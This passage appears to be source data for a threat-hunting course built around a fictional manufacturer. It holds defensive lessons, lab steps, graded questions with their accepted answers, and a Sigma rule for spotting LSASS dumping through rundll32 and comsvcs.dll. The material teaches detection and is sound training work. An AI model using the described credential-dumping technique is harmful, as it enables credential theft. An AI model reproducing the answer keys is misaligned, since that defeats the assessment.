          { text: 'Hunt 1: write a testable hypothesis for scheduled-task persistence. In Kestrel Search, stack the inventory by task with a distinct count of hosts (stats dc(host) AS hosts BY task) and sort ascending.', min: 9 },
          { text: 'Hunt 1: review every task found on fewer than 5 hosts by searching the inventory for it. Record host, command, run_as, author and registered date, check it against the IT notes below, and give each a verdict with its evidence.', min: 7 },
          { text: 'Hunt 2: write a hypothesis, then stack the proxy summary by user_agent with dc(host), sum(requests) and values(dest_domain), sorted by hosts. Pivot on each rare user agent to host, user, destination, days and first and last seen times, and check it against the IT notes below.', min: 12 },
          { text: 'Hunt 3: write a hypothesis, stack the Sysmon data by SourceImage and GrantedAccess with count and dc(Computer), decode each mask with the rights table from the lesson, and investigate every pair not in the approved-reader baseline against the change calendar.', min: 13 },
          { text: 'In the ATT&CK Navigator (Week 9 scenario), open a new tab, Create New Layer (Enterprise) and name it W9 hunts in layer settings. Select T1053.005 (Hunt 1), T1071.001 (Hunt 2) and T1003.001 (Hunt 3) with search & multiselect, set scoring to 1 and add your verdict as the comment. Use Create Layer from Other Layers for tasks 10 and 11, in one sitting: the Navigator does not save.', min: 9 },
          { text: 'Answer the graded questions, then note any link between the three hunts.', min: 6 }
        ],
        data: `<h4>IT notes on known scripts and tasks</h4>
<table>
<tr><th>Host</th><th>Owner</th><th>Note</th></tr>
<tr><td>KST-IT-WS-002</td><td>jsmith</td><td>Ticket-sync script calls the ticketing vendor API with curl. Documented in runbook RB-118.</td></tr>
<tr><td>KST-ENG-WS-022</td><td>bwalsh</td><td>Parts-library sync script in Python against the CAD library vendor API. Approved exception EXC-027.</td></tr>
<tr><td>KST-HR-WS-003, KST-HR-WS-005</td><td>adm_jsmith</td><td>Change CHG-2226 (14 October 2026): scheduled task \\Kestrel\\PrinterFix restarts the print spooler (net stop spooler, net start spooler) on the two HR desktops attached to the badge printer, whose driver hangs. Runs as SYSTEM.</td></tr>
<tr><td>KST-LT-0302, KST-LT-0309, KST-LT-0314</td><td>Plant 1 maintenance</td><td>Software inventory: PumpCalc 5.2 (PumpCalc Engineering), three licensed seats, installed by the vendor on 3 August 2026. The installer creates the task \\PumpCalc License Check, which runs C:\\Program Files\\PumpCalc\\lic.exe /check.</td></tr>
</table>
<h4>Approved LSASS readers (baseline from January 2027)</h4>
<table>
<tr><th>SourceImage</th><th>Expected GrantedAccess</th></tr>
<tr><td>C:\\Windows\\system32\\svchost.exe</td><td>0x1000</td></tr>
<tr><td>C:\\Program Files\\EDR Agent\\edrsvc.exe</td><td>0x1410</td></tr>
<tr><td>C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26010.5-0\\MsMpEng.exe</td><td>0x1400</td></tr>
<tr><td>C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe (servers)</td><td>0x1000</td></tr>
</table>
<h4>Change calendar, 18 January to 7 February 2027</h4>
<table>
<tr><th>Change</th><th>Window (CST)</th><th>Description</th></tr>
<tr><td>CHG-2284</td><td>19 to 21 January</td><td>Monthly Windows patching, all workstations</td></tr>
<tr><td>CHG-2291</td><td>26 to 29 January</td><td>External penetration test by Ridgeline Security. Scope: engineering VLAN 10.10.30.0/24 and KST-SQL-01, including credential-access testing. Tester account: adm_tgrant.</td></tr>
<tr><td>CHG-2296</td><td>3 February</td><td>EDR agent upgrade to 7.2 on servers</td></tr>
<tr><td>CHG-2299</td><td>5 February</td><td>Firewall rule review, DMZ</td></tr>
</table>`,
        tasks: [
          { q: 'Hunt 1: how many distinct scheduled task names (full path) are in the inventory?', accept: ['13', 'thirteen'], hint: '| inputlookup d3_schtasks_inventory_2027_03_09 | stats dc(task)', explain: '13 distinct tasks. Nine are on all 63 hosts (five Windows built-ins, InventoryAgent, MapDrives, PDFSuite Update Task, BrowserUpdateTaskMachineCore), one is on 35 hosts, and three are in the tail: PumpCalc License Check (3), \\Kestrel\\PrinterFix (2) and \\SystemHealthMonitor (1).' },
          { q: 'Hunt 1: which task is found on exactly one host? (task name)', accept: ['systemhealthmonitor', '\\systemhealthmonitor'], hint: 'Stack with stats dc(host) AS hosts BY task and sort hosts ascending.', explain: '\\SystemHealthMonitor is on one host only. PrinterFix (2 HR hosts, author adm_jsmith, registered 14 October 2026) matches change CHG-2226 in the IT notes, and PumpCalc License Check (3 Plant 1 laptops, a Program Files path, registered 3 August 2026) matches the PumpCalc software inventory entry: rare, but each has a recorded reason.' },
          { q: 'Hunt 1: which host has that task?', accept: ['kst-lt-0318', 'kst-lt-0318.corp.kestrelmfg.example'], hint: 'Add | search task="*<name from the previous task>" to the inputlookup and table the row.', explain: 'KST-LT-0318, a Plant 1 laptop. The task runs C:\\Users\\Public\\Libraries\\svchost.exe with a --config file and --background, as KESTREL\\rcole, registered by rcole on 2027-01-29 at 02:13 UTC. svchost.exe never lives in C:\\Users\\Public, so the name is a disguise (T1036.005 Match Legitimate Resource Name or Location), and the persistence method is T1053.005.' },
          { q: 'Hunt 2: how many distinct user-agent strings does the proxy summary contain?', accept: ['10', 'ten'], hint: 'stats dc(user_agent)', explain: 'Ten: Chrome, Edge, Outlook, BITS, CryptoAPI, PDFSuite-Updater, EDRAgent, curl, python-requests, and an old MSIE 7.0 string. The last three are each seen on a single host.' },
          { q: 'Hunt 2: after you rule out the two scripts in the IT notes, which host is the only source of the remaining rare user agent?', accept: ['kst-lt-0318', 'kst-lt-0318.corp.kestrelmfg.example'], hint: 'Which single-host user agent is not curl or python-requests?', explain: 'KST-LT-0318 is the only host sending Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.0), a browser string from 2006 that no Kestrel browser sends. The same laptop surfaced in Hunt 1: two independent hunts point at one host.' },
          { q: 'Hunt 2: which destination domain does that user agent talk to?', accept: ['pool.hashfarm.test'], hint: 'Search the proxy summary for user_agent="Mozilla/4.0*" and table date_utc, first_seen_utc, last_seen_utc, dest_domain and requests.', explain: 'pool.hashfarm.test (203.0.113.64), every day including weekends, about 1,400 requests a day from just after midnight to just before midnight UTC. A disguised binary in C:\\Users\\Public, launched by a task with --config and --background, talking around the clock to a "pool" host strongly suggests a cryptocurrency miner (T1496 Resource Hijacking). Escalate KST-LT-0318 to Tier 2.' },
          { q: 'Hunt 3: which SourceImage (file name only) accesses LSASS but is not in the approved-reader baseline?', accept: ['lsx.exe', 'lsx', 'c:\\users\\adm_tgrant\\appdata\\local\\temp\\pt\\lsx.exe'], hint: 'Stack by SourceImage and GrantedAccess and sort by count ascending; compare each pair with the baseline table.', explain: 'lsx.exe, run from C:\\Users\\adm_tgrant\\AppData\\Local\\Temp\\pt\\ on KST-ENG-WS-004. It produced 2 events; every other pair matches the baseline.' },
          { q: 'Hunt 3: what GrantedAccess value did that process receive?', accept: ['0x1010', '1010'], hint: 'Table Computer, SourceUser, GrantedAccess and CallTrace for its events.', explain: '0x1010 = PROCESS_QUERY_LIMITED_INFORMATION (0x1000) + PROCESS_VM_READ (0x0010): enough to read LSASS memory, which is what credential-dumping tools need.' },
          { q: 'Hunt 3: which change ticket authorizes that process\'s activity?', accept: ['chg-2291', '2291'], hint: 'Table the time, Computer and SourceUser of its events, convert the time to CST, and compare all three with the change calendar.', explain: 'CHG-2291, the Ridgeline Security penetration test: 26 to 29 January, engineering VLAN in scope, credential-access testing allowed, tester account adm_tgrant. The event at 09:12 CST on 27 January falls inside the window. Verdict: benign true positive. Record it in the hunt log, and note that Kestrel has no alert for this behavior: the pentest was only visible because you hunted.' },
          { q: 'ATT&CK: Create Layer from Other Layers with a score expression that keeps the COPPER FOUNDRY techniques your W9 hunts layer does not score (for example a > 0 and d == 0, using the letters on your tabs). How many techniques score 1 (not yet hunted)?', accept: ['8', 'eight'], hint: 'The tab letters show while the Create Layer from Other Layers panel is open. Sort Numerically Descending and count each technique scored 1 once.', explain: 'Eight. COPPER FOUNDRY uses 11 techniques and this week\'s three hunts covered T1053.005, T1071.001 and T1003.001. The other eight (T1190, T1133, T1078.002, T1021.001, T1036.004, T1218.011, T1560.001, T1567.002) are still un-hunted: that list is the start of Thursday\'s hunt plan.' },
          { q: 'ATT&CK: create one more layer from that not-yet-hunted layer and Kestrel hunt data, keeping techniques scored in both (for example e > 0 and c > 0). Which COPPER FOUNDRY technique ID drops out because Kestrel has no data to hunt it?', accept: ['t1190'], hint: 'Only techniques scored in both layers score 1. Find the one technique that disappears, and read its comment in Kestrel hunt data.', explain: 'T1190 Exploit Public-Facing Application. KST-VPN-01\'s system and exploit logs are not forwarded to Splunk and Suricata has no signatures for the appliance, so Kestrel cannot hunt VPN exploitation at all. That is a visibility gap to record in the hunt package and raise with Dana Whitfield, not something a hunter can fix with a cleverer query.' }
        ]
      },
      check: { questions: [
        { q: 'After reading an ISAC report about a ransomware affiliate that uses PsExec for lateral movement, an analyst searches 60 days of service-creation events across all servers. Which type of hunt is this?', options: ['Analytics-driven', 'Intel-driven', 'Incident response', 'Vulnerability scanning'], answer: 1, explain: 'The trigger was a specific intelligence report about an actor, so it is an intel-driven hunt. An analytics-driven hunt would start from a statistical or machine-learning lead.' },
        { q: 'Which hypothesis is the BEST starting point for a hunt?', options: ['Attackers might be in the network somewhere, so search every log source for anything unusual this month', 'Check all the servers for malware with the EDR, then widen the search to workstations if something turns up', 'If LSASS was dumped on an engineering workstation in the last 30 days, Sysmon event 10 will show a reader outside the approved baseline', 'Look for anything unusual in the firewall logs over the last 30 days and investigate what stands out'], answer: 2, explain: 'A good hypothesis names the behavior, the scope, the data source and the time range, and can be proven false. The other options cannot be tested or finished.' },
        { q: 'An analyst stacks scheduled tasks across 900 hosts and finds that a user\'s OneDrive task appears 900 times, each with a different name because the name contains the user\'s SID. What should the analyst do before reviewing the tail?', options: ['Treat all 900 as rare and open a ticket to investigate each one', 'Delete the OneDrive tasks from all hosts', 'Stack by event count instead of host count, so the OneDrive tasks group together','Normalize the task names by removing the SID, then stack again'], answer: 3, explain: 'Values that are unique by design make everything look rare. Normalizing (stripping SIDs, GUIDs, versions) lets genuinely rare items stand out.' },
        { q: 'Why do hunters usually stack by the number of distinct hosts rather than the number of events?', options: ['Host counts are faster to calculate, so the hunt finishes sooner on large data sets and uses less memory', 'A noisy legitimate program on one host can produce many events, while an intrusion usually touches few hosts', 'Event counts are not available in most SIEMs once logs are older than a few days', 'Distinct host counts remove the need for a baseline, because rarity across hosts proves that an item is malicious'], answer: 1, explain: 'Event volume reflects how chatty a program is, not how widespread it is. Rarity across hosts is the better signal for attacker artifacts.' },
        { q: 'Sysmon event 10 shows a process opening lsass.exe with GrantedAccess 0x1410. What does this mask allow?', options: ['Querying information and reading LSASS memory', 'Only reading the process name', 'Terminating LSASS', 'Writing code into LSASS and starting a thread'], answer: 0, explain: '0x1410 = 0x1000 (query limited) + 0x0400 (query information) + 0x0010 (VM_READ). VM_READ allows reading memory, which is what credential theft needs. It does not include terminate (0x0001), write (0x0020) or create thread (0x0002).' },
        { q: 'A hunt finds the EDR agent opening LSASS with 0x1410 on every host. What is the BEST interpretation?', options: ['Every host is compromised, because 0x1410 includes VM_READ and that is credential theft', 'Sysmon is misconfigured and should stop logging event 10 for security products', 'The EDR agent is a legitimate reader; confirm its full path and signer, and add the pair to the baseline', 'Block the EDR agent from accessing LSASS so the mask stops appearing in the hunt'], answer: 2, explain: 'Security products read LSASS to protect it. The mask alone is not a verdict. Verify the full path and signature, then record it as approved so the hunt can focus on what is left.' },
        { q: 'Which log source BEST shows that a scheduled task was registered on a Windows host, including the task\'s XML definition?', options: ['Security event 4698', 'Security event 4625', 'Sysmon event 3', 'Task Scheduler event 201'], answer: 0, explain: 'Security 4698 (a scheduled task was created) includes the task XML when Other Object Access auditing is enabled. 4625 is a failed logon, Sysmon 3 is a network connection, and Task Scheduler 201 is "action completed."' },
        { q: 'A proxy user-agent stack shows python-requests on one engineering workstation. The owner says it is an approved script. What should the hunter do?', options: ['Ignore it and move on: the owner has confirmed it is approved, so the hunt log does not need an entry or any evidence', 'Verify the approval and the destinations, record the verdict and the evidence in the hunt log, and consider adding it to the baseline', 'Block the python-requests user agent at the proxy for every user, so that each script that uses it must be reviewed and approved again','Reimage the workstation, because scripting libraries on engineering hosts break policy'], answer: 1, explain: 'Rare items that turn out to be benign still need a recorded verdict with evidence, so the next hunter does not repeat the work and the baseline improves.' },
        { q: 'An actor\'s implant sends a current Chrome user-agent string. Which feature in proxy logs would MOST likely still reveal its beacon?', options: ['The user agent appears on many hosts at once, which in proxy data only happens when an implant has spread through the network','Requests in SYSTEM or machine-account context at a perfectly regular interval to a destination no other host visits', 'The traffic uses TCP port 443, which browsers do not use for background requests', 'The bytes downloaded per request are larger than the average for that user agent across the rest of the fleet'], answer: 1, explain: 'Copying a browser string puts the implant in the head of the user-agent stack, so you need other features: a non-human account, mechanical timing and a destination only that host uses.' },
        { q: 'A two-week hunt for credential dumping finds nothing malicious. What is the MOST valuable output?', options: ['No output: the hunt failed, so the time is recorded against the hypothesis and it is retired', 'A request to buy a new EDR product, because the current tools could not find the technique', 'An incident ticket, so the two weeks of hunting are tracked against an incident number', 'A documented negative result with the data and time range searched, an updated baseline and a proposed detection'], answer: 3, explain: 'A hunt that finds nothing still produces knowledge: what was checked, what normal looks like, and a detection so the behavior is caught automatically next time. That is the "inform and enrich" step of the hunting loop.' }
      ] },
      submit: {
        prompt: 'Write the hunt log entry for Hunt 1 and Hunt 3 (one paragraph or short list each). For each: the hypothesis as you wrote it, the data and time range searched, the stacking method and cut-off, every tail item with its verdict and evidence, and one proposed detection. Then write two or three sentences on what Hunt 2 added to Hunt 1, what your W9 hunts layer shows is still un-hunted or cannot be hunted, and what you recommend Tier 2 do first with the host your hunts point to.',
        minWords: 200,
        rubric: [
          'Hypotheses are specific, scoped and testable',
          'Data source, scope and time range are stated for each hunt',
          'Every tail item has a verdict backed by evidence from the data or the change calendar',
          'Each proposed detection is concrete enough to build',
          'The link between Hunt 1 and Hunt 2 is explained and the recommendation is proportionate'
        ]
      }
    },
    {
      n: 4,
      title: 'Scenario "Advisory"',
      learn: { html: `
<p>Today you put the week together. An advisory arrives, the indicators find nothing, and the behavior finds everything. Before the scenario, two skills that turn a hunt into lasting value: documenting it, and converting what you found into detections.</p>

<h4>Why the IOC sweep comes back empty</h4>
<p>Actors who expect to be written about plan for it. COPPER FOUNDRY rotates infrastructure every few weeks, and AA27-063A lists indicators observed up to 10 February. If the actor reached Kestrel after that date, its servers, domains and even its implant hash will be new. A clean sweep is useful (it is cheap and quick, and it rules out the documented infrastructure) but it says nothing about the actor's current infrastructure. What does not rotate is how the operators work: the way they name scheduled tasks, the tool they use to dump LSASS, the hours they operate, the way they stage and upload data. That is why AA27-063A told defenders to prioritize behavior.</p>

<h4>From advisory to hunt plan</h4>
<p>Turn each technique in the advisory into a hypothesis with a data source and a method. For AA27-063A at Kestrel:</p>
<table>
<tr><th>Technique</th><th>Hypothesis</th><th>Data</th><th>Method</th></tr>
<tr><td>T1053.005, T1036.004</td><td>The actor registered SYSTEM tasks under fake \\Microsoft\\Windows\\ folders on engineering hosts or servers.</td><td>Task inventory; Task Scheduler 106; Security 4698</td><td>Stack by task, compare tail with the gold image, check author and registered date</td></tr>
<tr><td>T1003.001, T1218.011</td><td>The actor dumped LSASS with rundll32 and comsvcs.dll.</td><td>Sysmon event 10</td><td>Stack SourceImage and GrantedAccess against approved readers; search CallTrace for comsvcs.dll</td></tr>
<tr><td>T1071.001</td><td>An implant beacons over HTTPS every five minutes in SYSTEM context.</td><td>Proxy, DNS</td><td>Machine-account (<code>HOST$</code>) users, about 288 requests a day, destinations visited by very few hosts</td></tr>
<tr><td>T1133, T1078.002</td><td>The actor uses VPN with valid accounts at night.</td><td>VPN logs</td><td>Sessions between 21:00 and 02:00 CST, new source IPs per user, repeated MFA denials before a success</td></tr>
<tr><td>T1560.001, T1567.002</td><td>Data was staged and uploaded from a file server.</td><td>EDR file events, proxy</td><td>7za.exe or unknown binaries in ProgramData; largest bytes_out per server</td></tr>
</table>
<p>Start with the hunt most likely to give a clean signal in the data you trust most, then pivot. One finding gives you a host, an account and a time, and each of those narrows the next search.</p>

<h4>Pivoting and building the timeline</h4>
<p>Once a hunt finds something, stop stacking and start pivoting. From a host, look at everything else that host did around the same time: files written, connections made, logons received. From an account, look at everywhere else it signed in. From a time, look at what happened across the environment in the surrounding hour. Write each fact into a timeline with the source and the time zone. Kestrel's log exports in this scenario are all UTC; leadership reads CST (UTC-6 until 14 March, when daylight saving time starts). Put both in the final report.</p>

<h4>Documenting a hunt</h4>
<p>A hunt that lives only in an analyst's head is lost when that analyst goes home. Kestrel records every hunt in the same format, and the bundle of documents for one hunt is called the <strong>hunt package</strong>:</p>
<table>
<tr><th>Section</th><th>Contents</th></tr>
<tr><td>Header</td><td>Hunt ID, analyst, dates, trigger (intel, hypothesis, analytics), related intel such as AA27-063A</td></tr>
<tr><td>Hypotheses</td><td>Each one written so it can be proven false, with its ATT&amp;CK technique</td></tr>
<tr><td>Scope and data</td><td>Hosts, accounts and time range; each data source used; known gaps (for example, no Sysmon on finance laptops, no DNS logs at Plant 2)</td></tr>
<tr><td>Method</td><td>The exact queries, stacking fields, cut-offs and baselines, so someone else can rerun the hunt</td></tr>
<tr><td>Results</td><td>Findings and negative results, each tail item with a verdict and evidence</td></tr>
<tr><td>Timeline</td><td>Every relevant event in order, with UTC and local time and the source</td></tr>
<tr><td>Indicators</td><td>New indicators found, ready for MISP, with to_ids decisions and TLP</td></tr>
<tr><td>Detections</td><td>New or improved detection rules, with test results</td></tr>
<tr><td>Recommendations and hand-off</td><td>What incident response, IT and leadership need to do next, with owners</td></tr>
</table>
<p>Negative results belong in the package. "We stacked Sysmon event 10 on all 42 servers and engineering workstations for 30 days and every reader matched the baseline" is a finding: it lets the next hunter skip that check, or rerun it quickly.</p>

<h4>Turning findings into detections</h4>
<p>The last step of the hunting loop is to make sure nobody has to find this by hand again. The hunt query is a starting point, not a finished rule. A detection needs to be precise enough to alert rarely, broad enough to catch variations, and documented. <strong>Sigma</strong> is an open, vendor-neutral format for writing log detections in YAML. One Sigma rule can be converted for Splunk, Elastic, Microsoft Sentinel and other back ends with the sigma-cli tool, for example <code>sigma convert -t splunk -p sysmon lsass_rundll32.yml</code>. A rule for the LSASS behavior in AA27-063A:</p>
<pre class="data">title: LSASS Access by Rundll32 or Through comsvcs.dll
id: 3b8f1c2e-7a4d-4e9b-9c1f-2d6e8a5b7c40
status: experimental
description: Detects rundll32.exe opening lsass.exe, or any process opening lsass.exe with comsvcs.dll in the call trace, as described in AA27-063A.
references:
  - Kestrel hunt H-2027-014
author: Kestrel SOC
date: 2027-03-11
tags:
  - attack.credential-access
  - attack.t1003.001
  - attack.stealth
  - attack.t1218.011
logsource:
  category: process_access
  product: windows
detection:
  target:
    TargetImage|endswith: '\\lsass.exe'
  by_rundll32:
    SourceImage|endswith: '\\rundll32.exe'
  by_comsvcs:
    CallTrace|contains: 'comsvcs.dll'
  condition: target and (by_rundll32 or by_comsvcs)
falsepositives:
  - None known at Kestrel; validated against 30 days of Sysmon event 10
level: high</pre>
<p>Before a new rule goes live, test it both ways. Run it against the hunt data to confirm it fires on the real event (a true positive). Run it against at least 30 days of normal data to count false positives. If it fires on approved activity, tune it with exact allowlist entries (full path and signer, not just a file name), never by deleting the core logic. Record the rule's ATT&amp;CK technique so coverage maps stay accurate.</p>
<p>Some findings make better detections than others. The fake \\Microsoft\\Windows\\ task path is an annoying-level artifact: easy to alert on, but the actor can rename it. "A scheduled task registered by a non-administrative user account that runs as SYSTEM from C:\\ProgramData" describes the technique, and it survives a rename. Aim as high on the Pyramid of Pain as your data allows.</p>

<h4>Feeding intelligence back</h4>
<p>The hunt also produces intelligence. New C2 domains, IPs and hashes go into the MISP event with to_ids set and a sighting recorded. Telling the ISAC that COPPER FOUNDRY is now using new infrastructure, at a TLP level Kestrel's leadership approves, helps the next member find them faster. That is the feedback phase of the intelligence life cycle from Monday, and it is how a sector gets ahead of an actor instead of reading about it a month later.</p>
<div class="callout"><strong>Exam tip:</strong> when a scenario says indicators found nothing but the advisory describes behavior, the next step is a TTP-based hunt. When a hunt confirms malicious activity, the next step is to escalate to incident response (and preserve evidence), not to keep hunting alone or to start cleaning up hosts yourself.</div>
` },
      lab: {
        title: 'Scenario "Advisory": hunt COPPER FOUNDRY in Kestrel Search and Kestrel EDR',
        intro: `<p>Thursday, 11 March 2027, 08:00 CST. AA27-063A (COPPER FOUNDRY) arrived a week ago, and Monday's KST-9104 became hunt H-2027-014. Dana Whitfield wants an answer for the CISO by end of day: is COPPER FOUNDRY in Kestrel? Start with the cheap check: sweep the same 30 days of proxy, DNS and EDR file data with the advisory's ten indicators, which are loaded in Kestrel Search as the lookup <code>aa27_063a_iocs</code> (field <code>indicator</code>). Then hunt the advisory's behaviors in Kestrel Search with three new collections from the 30 Engineering workstations and 12 servers and the VPN appliance:</p>
<ul>
<li>the scheduled task inventory collected 10 March: <code>| inputlookup d4_schtasks_eng_servers_2027_03_10</code></li>
<li>30 days of Sysmon event 10 against lsass.exe: <code>index=wineventlog source="w09-d4-sysmon10-lsass-30d.csv"</code></li>
<li>the KST-VPN-01 session log: <code>index=vpn sourcetype=kestrel:vpn</code></li>
</ul>
<p>When the data points at a host, open it in Kestrel EDR and follow the actor's sessions there. The hunt is read-only: escalate, do not contain. All exports are in UTC; Kestrel is on CST (UTC-6) until 14 March. The approved LSASS readers from Wednesday's lab are still current.</p>`,
        tools: [
          { id: 'edr', scenario: 'w09-advisory', label: 'Open Kestrel EDR (hunt H-2027-014)' },
          { id: 'intel', scenario: 'w09-advisories', label: 'Open AA27-063A in the Threat Intel Platform' }
        ],
        search: { datasets: ['w09-kestrel-proxy-30d', 'w09-kestrel-dns-30d', 'w09-kestrel-edr-file-events-30d', 'w09-aa27-063a-iocs', 'w09-d4-schtasks-eng-servers-2027-03-10', 'w09-d4-sysmon10-lsass-30d', 'w09-kst-vpn-01-2027-02-06-to-03-07'], query: 'index=summary sourcetype=kestrel:proxy:daily | lookup aa27_063a_iocs indicator AS dest_domain OUTPUT type AS hit_domain | lookup aa27_063a_iocs indicator AS dest_ip OUTPUT type AS hit_ip | where isnotnull(hit_domain) OR isnotnull(hit_ip) | stats count', earliest: '02/06/2027:00:00:00', latest: '03/08/2027:00:00:00' },
        steps: [
          { text: 'Sweep with the aa27_063a_iocs lookup: the preloaded search covers the proxy summary; repeat the pattern for query and answer in the DNS summary and for sha256 in the EDR file events. Record exactly what you searched and the result.', min: 8 },
          { text: 'Write three hunt hypotheses from AA27-063A\'s TTPs (persistence, credential access, VPN access with valid accounts), each with its data source.', min: 4 },
          { text: 'Stack the Engineering and server task inventory by task with dc(host) and compare every task on fewer than 5 hosts with the gold-image list below. Read the author and registered fields of anything unapproved.', min: 7 },
          { text: 'Stack the 30-day Sysmon event 10 data by SourceImage and GrantedAccess against the approved readers. Table the outlier\'s time, host, user and CallTrace.', min: 6 },
          { text: 'Stack the VPN log by user and src_ip, and read the failures and sessions of the account whose task you found, against that user\'s normal hours and home address in the environment notes. In Kestrel EDR, open the host where the task was registered first: Persistence, then the Timeline around the first suspicious VPN session, the Storyline for that session, and the Network tab. Find the session source, the LSASS dump and the beacon.', min: 13 },
          { text: 'Pivot: in Kestrel EDR search logons whose src is that workstation\'s IP address and open the other host that has the task; in Kestrel Search check the proxy rows for both hosts\' machine accounts and the largest upload from the second host. Build a timeline in UTC and CST from the first failed VPN sign-in to the last upload.', min: 11 },
          { text: 'List the actor\'s new infrastructure and file hashes for the MISP event, with an IDS decision for each, and answer the graded questions.', min: 6 }
        ],
        data: `<h4>Gold-image and approved scheduled tasks (Engineering workstations and servers)</h4>
<table>
<tr><th>Task</th><th>Where</th></tr>
<tr><td>\\Microsoft\\Windows\\Defrag\\ScheduledDefrag, \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup, \\Microsoft\\Windows\\Time Synchronization\\SynchronizeTime, \\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan, \\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start</td><td>All (Windows built-in)</td></tr>
<tr><td>\\Kestrel\\InventoryAgent</td><td>All</td></tr>
<tr><td>\\Kestrel\\MapDrives, \\PDFSuite Update Task, \\BrowserUpdateTaskMachineCore, \\BrowserUpdateTaskMachineUA, \\CADWorks License Monitor</td><td>Engineering workstations</td></tr>
<tr><td>\\Kestrel\\BackupAgent</td><td>Servers</td></tr>
<tr><td>\\Kestrel\\SQLMaint</td><td>KST-SQL-01 only (CHG-2140, November 2025)</td></tr>
</table>
<h4>Environment notes</h4>
<ul>
<li>Engineering users are local administrators on their own workstations (risk exception RISK-014).</li>
<li>Request REQ-5521: on 19 February 2027, adm_jsmith signed in to KST-ENG-WS-029 over RDP from KST-IT-WS-002 to fix a CAD display driver for smarsh.</li>
<li>smarsh (Sofia Marsh) works on site in Kansas City, 07:30 to 16:30 CST, and sometimes uses the VPN from home (198.51.100.37) in the afternoon.</li>
<li>jsmith was the on-call IT engineer from 15 to 21 February and connects over VPN from home when paged.</li>
</ul>`,
        tasks: [
          { q: 'How many rows across the proxy, DNS and EDR file data match any of AA27-063A\'s ten indicators?', accept: ['0', 'zero', 'none'], hint: 'Use the aa27_063a_iocs lookup against dest_domain and dest_ip (proxy), query and answer (DNS), and sha256 (EDR).', explain: 'Zero. None of the advisory\'s IPs, domains or hashes appear anywhere in 30 days. That proves only that the documented infrastructure was not used here in that period. The actor rotated it, exactly as the advisory warned.' },
          { q: 'Which scheduled task in the Engineering and server inventory is not in the gold-image list? (task name)', accept: ['synchealthcheck', '\\microsoft\\windows\\devicesync\\synchealthcheck', 'microsoft\\windows\\devicesync\\synchealthcheck'], hint: 'Stack by task with dc(host). Two tasks are on 1 or 2 hosts; only one of them is unapproved.', explain: '\\Microsoft\\Windows\\DeviceSync\\SyncHealthCheck, on 2 hosts. It runs C:\\ProgramData\\Microsoft\\DeviceSync\\devsync.exe -k netsvc as SYSTEM, which matches AA27-063A\'s description: a Windows-looking folder, a binary under ProgramData\\Microsoft, registered by a user account (T1053.005, T1036.004). \\Kestrel\\SQLMaint is also rare but approved under CHG-2140. A cut-off of "fewer than 2 hosts" would have missed SyncHealthCheck.' },
          { q: 'On which host was that task registered first?', accept: ['kst-eng-ws-029', 'kst-eng-ws-029.corp.kestrelmfg.example'], hint: 'Table host, author and registered for the task and sort by registered.', explain: 'KST-ENG-WS-029, registered 2027-02-23 05:14:22 UTC (23:14 CST on 22 February). The second copy on KST-FS-01 was registered on 25 February.' },
          { q: 'Which account registered (author) the task on that first host?', accept: ['smarsh', 'kestrel\\smarsh', 'corp\\smarsh'], hint: 'Read the author field.', explain: 'KESTREL\\smarsh. Sofia Marsh works on site until 16:30 CST, yet the VPN log shows smarsh connecting from 198.51.100.97 at 04:58 UTC after two MFA pushes were denied the night before. That is the actor using her valid account (T1078.002) over the VPN (T1133). As a local administrator under RISK-014, the account could register a SYSTEM task.' },
          { q: 'Which process accessed LSASS on that host outside the approved-reader baseline? (file name)', accept: ['rundll32.exe', 'rundll32'], hint: 'Stack the 30-day Sysmon data by SourceImage and GrantedAccess. One pair occurs once.', explain: 'C:\\Windows\\System32\\rundll32.exe on KST-ENG-WS-029 at 2027-02-23 05:31:07 UTC, run as KESTREL\\smarsh, GrantedAccess 0x1FFFFF (full access, including PROCESS_VM_READ) and comsvcs.dll in the CallTrace: the comsvcs.dll MiniDump method from the advisory (T1003.001, T1218.011).' },
          { q: 'In Kestrel EDR, where did that process write the LSASS dump? (full path)', accept: ['c:\\programdata\\microsoft\\devicesync\\d.tmp', 'programdata\\microsoft\\devicesync\\d.tmp', 'd.tmp'], hint: 'Open the Storyline on the first host for 23 February and read that process\'s command line, or search type:file AND pid:<its SourceProcessId from Sysmon>.', explain: 'C:\\ProgramData\\Microsoft\\DeviceSync\\d.tmp, about 49 MB, written at 05:31:11 UTC. The timeline shows rdpclip.exe reading it at 05:46 (the dump was copied off over the RDP clipboard) and cmd.exe deleting it at 06:58. The Sysmon data told you LSASS was opened; only the EDR command line and file events show where the credentials went.' },
          { q: 'From which internal IP address did the actor\'s RDP session to KST-ENG-WS-029 on 23 February come?', accept: ['10.60.4.37'], hint: 'In Kestrel EDR, find the logon with logonType 10 on 23 February (or the network accept on port 3389) and read its source.', explain: '10.60.4.37, an address in the VPN pool (10.60.0.0/16). The VPN log shows that exact address assigned to smarsh\'s session from 198.51.100.97 at 04:58:41 UTC. Matching the VPN assignment to the RDP source is what ties the outside sign-in to the workstation (T1021.001).' },
          { q: 'Which account registered the same task on KST-FS-01?', accept: ['adm_jsmith', 'kestrel\\adm_jsmith', 'corp\\adm_jsmith'], hint: 'Filter the inventory on the task name and read the author for KST-FS-01.', explain: 'KESTREL\\adm_jsmith, on 2027-02-25 at 09:38:02 UTC (03:38 CST), over RDP from KST-ENG-WS-029 during an smarsh VPN session from the same actor IP. adm_jsmith had signed in to KST-ENG-WS-029 on 19 February (REQ-5521) and left the session disconnected, so his credentials were in LSASS when it was dumped on 23 February. Treat adm_jsmith as compromised. This is the same week as the Week 7 intrusion, by a different actor: two separate intruders reached the same privileged account within days, before the coordinated credential reset on Friday 26 February. Attackers go after admin accounts again and again.' },
          { q: 'Which new C2 domain do both infected hosts contact?', accept: ['sync.devicetelemetry.test'], hint: 'Search the proxy summary for the machine accounts of both hosts (user="<HOSTNAME>$") and look for a destination no other host visits, or open the Network tab in EDR.', explain: 'sync.devicetelemetry.test (203.0.113.63): machine-account traffic with a Chrome user agent, 287 requests on every full day (one every five minutes), from devsync.exe running as SYSTEM, starting 05:20 UTC on 23 February on KST-ENG-WS-029 and 09:41 UTC on 25 February on KST-FS-01. It is not in the advisory, so it is new infrastructure for the MISP event.' },
